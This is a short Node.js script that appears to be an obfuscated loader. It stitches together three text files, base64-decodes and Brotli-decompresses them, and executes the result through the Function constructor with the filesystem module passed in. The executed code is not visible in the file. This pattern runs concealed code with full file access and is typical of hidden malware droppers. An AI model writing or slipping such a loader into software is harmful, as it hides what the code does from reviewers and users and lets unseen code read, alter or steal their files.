import { readFileSync } from 'node:fs';
import { brotliDecompressSync } from 'node:zlib';

const data = ['d1.txt', 'd2.txt', 'd3.txt']
  .map(x => readFileSync(new URL(x, import.meta.url), 'utf8')).join('');
Function('e', brotliDecompressSync(Buffer.from(data, 'base64')))(await import('node:fs'));
